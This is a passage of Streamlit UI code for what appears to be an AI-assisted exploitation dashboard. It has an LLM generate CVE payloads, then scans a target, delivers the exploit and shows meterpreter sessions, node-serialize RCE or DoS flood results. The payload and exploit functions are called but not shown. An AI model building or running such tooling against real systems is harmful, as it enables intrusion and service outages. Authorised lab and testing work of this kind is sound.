    eng_pill = pill(engine, "vio" if vuln["kind"] == "python" else "warn")
    st.markdown(f"""<div class='panel'>
      <div class='row'><span class='k'>vector</span><span class='vv'>{choice}</span></div>
      <div class='row'><span class='k'>cve</span><span class='vv'>{vuln['cve']}</span></div>
      <div class='row'><span class='k'>service</span><span class='vv'>{vuln['service']}</span></div>
      <div class='row'><span class='k'>module</span><span class='vv'>{vuln['module']}</span></div>
      <div class='row'><span class='k'>engine</span><span class='vv'>{eng_pill}</span></div>
      <div class='row'><span class='k'>status</span><span class='vv'>{stat}</span></div>
      <div class='desc'>{vuln['desc']}</div></div>""", unsafe_allow_html=True)
if vuln.get("destructive"):
    st.markdown(pill("⚠ DESTRUCTIVE — may crash the target (BSOD / service down)", "red"),
                unsafe_allow_html=True)

# reset downstream state when the vector changes
if st.session_state.get("_last_choice") != choice:
    st.session_state.update(generated=None, scanned=None, exploited=None, session=None,
                            scan_ok=False, sess_ok=False, cv=None, outcome={})
    st.session_state._last_choice = choice

# ---------------------------------------------------------------------------
# 02 — AI generates + cross-verify
# ---------------------------------------------------------------------------
stage("02", "Forge payload with AI", "deephat / whiterabbitneo v3", variant="v")
st.markdown(pill("WhiteRabbitNeo V3 (DeepHat) · 7B", "vio"), unsafe_allow_html=True)
if st.button("⬢  Forge payload"):
    with st.spinner("Querying model for the exploitation procedure…"):
        try:
            st.session_state.generated = llm_generate(
                vuln, target_ip, attacker_ip, lport, live, api_url, api_key, model)
        except Exception as e:
            st.session_state.generated = f"[model error] {e}"
        st.session_state.cv = cross_verify(st.session_state.generated, vuln, target_ip, attacker_ip, lport)
if st.session_state.generated:
    term(st.session_state.generated, path="deephat ⬢ output")
    if st.session_state.cv:
        ok_all, checks, passed = st.session_state.cv
        verdict = (pill(f"CROSS-VERIFY PASSED · {passed}/{len(checks)}", "ok") if ok_all
                   else pill(f"CROSS-VERIFY FLAGGED · {passed}/{len(checks)} matched", "red"))
        st.markdown(verdict, unsafe_allow_html=True)
        rows = "".join(
            f"<div class='ln {'pass' if ok else 'fail'}'>{'✓' if ok else '✗'} "
            f"{_html.escape(label)} → expects <b>{_html.escape(str(want))}</b></div>"
            for label, want, ok in checks)
        st.markdown(f"<div class='cv'>{rows}</div>", unsafe_allow_html=True)
        st.markdown("<div style='color:#46566a;font-family:IBM Plex Mono;font-size:0.68rem;"
                    "margin-top:4px'>Cross-verification checks the AI output against the known-good "
                    "reference before you run it — catches a hallucinated or wrong payload.</div>",
                    unsafe_allow_html=True)

# ---------------------------------------------------------------------------
# 03 — verify target
# ---------------------------------------------------------------------------
stage("03", "Verify target", "scan before exploit")
if st.button("◎  Scan target"):
    with st.spinner("Probing target condition…"):
        try:
            st.session_state.scanned, st.session_state.scan_ok = run_scanner(vuln, target_ip, live)
        except Exception as e:
            st.session_state.scanned, st.session_state.scan_ok = f"[scan error] {e}", False
if st.session_state.scanned:
    term(st.session_state.scanned)
    if st.session_state.scan_ok:
        st.markdown(pill("TARGET REACHABLE / VULNERABLE — CLEAR TO ENGAGE", "ok"), unsafe_allow_html=True)

# ---------------------------------------------------------------------------
# 04 — execute
# ---------------------------------------------------------------------------
stage("04", "Execute attack", "deliver payload")
dis = not st.session_state.scan_ok
if dis:
    st.markdown(pill("LOCKED — verify target first", "warn"), unsafe_allow_html=True)
btn_label = "▶  Execute"
if st.button(btn_label, disabled=dis):
    with st.spinner("Delivering payload…"):
        try:
            res = run_exploit(vuln, target_ip, attacker_ip, lport, live)
            st.session_state.exploited, st.session_state.sess_ok = res[0], res[1]
            st.session_state.outcome = res[2] if len(res) > 2 else {}
            if st.session_state.sess_ok:
                if vuln["kind"] == "metasploit":
                    st.session_state.session = session_proof(live)
                else:
                    st.session_state.session = st.session_state.exploited  # proof is inline
        except Exception as e:
            st.session_state.exploited, st.session_state.sess_ok = f"[exploit error] {e}", False
if st.session_state.exploited:
    term(st.session_state.exploited)
    if st.session_state.sess_ok:
        lbl = {"metasploit": "SESSION OPEN — REMOTE CODE EXECUTION",
               "python": ("RCE CONFIRMED" if vuln.get("runner") == "node" else "DoS EXECUTED — IMPACT MEASURED")}[vuln["kind"]]
        st.markdown(pill(lbl, "ok"), unsafe_allow_html=True)

# ---------------------------------------------------------------------------
# 05 — proof of control
# ---------------------------------------------------------------------------
stage("05", "Proof of control", "post-exploitation", variant="c")
if st.session_state.session:
    oc = st.session_state.outcome or {}
    if vuln["kind"] == "metasploit":
        term(st.session_state.session, path="meterpreter ⬢ session 1")
        uid = None
        m = re.search(r"Server username:\s*(.+)", st.session_state.session)
        if m:
            uid = m.group(1).strip()
        a_, b_, c_ = st.columns(3)
        a_.markdown(card("SESSION", "01 OPEN"), unsafe_allow_html=True)
        b_.markdown(card("PRIVILEGE", uid or "session active", size="1.05rem"), unsafe_allow_html=True)
        c_.markdown(card("VECTOR", vuln["cve"], size="1.0rem"), unsafe_allow_html=True)
    elif vuln.get("runner") == "node":
        term(st.session_state.session, path="python ⬢ node_serialize_exploit.py")
        a_, b_, c_ = st.columns(3)
        a_.markdown(card("RESULT", "RCE"), unsafe_allow_html=True)
        b_.markdown(card("COMMAND", oc.get("cmd", "whoami"), size="1.05rem"), unsafe_allow_html=True)
        c_.markdown(card("OUTPUT", (oc.get("result", "—") or "—")[:28], size="1.0rem"), unsafe_allow_html=True)
    else:  # dos
        term(st.session_state.session, path="python ⬢ dos_flood.py")
        a_, b_, c_ = st.columns(3)
        a_.markdown(card("ATTACK", "EXECUTED"), unsafe_allow_html=True)
        b_.markdown(card("SOCKETS", str(oc.get("opened", "—")), size="1.1rem"), unsafe_allow_html=True)
        c_.markdown(card("IMPACT", "DEGRADED" if oc.get("degraded") else "MEASURED",
                         color="#FF5B52" if oc.get("degraded") else "#35d6c4", size="1.05rem"),
                    unsafe_allow_html=True)
else:
    st.markdown("<div style='color:#46566a;font-family:IBM Plex Mono;font-size:0.78rem'>"
                "Awaiting a successful attack — session / RCE output / DoS impact lands here.</div>",
                unsafe_allow_html=True)
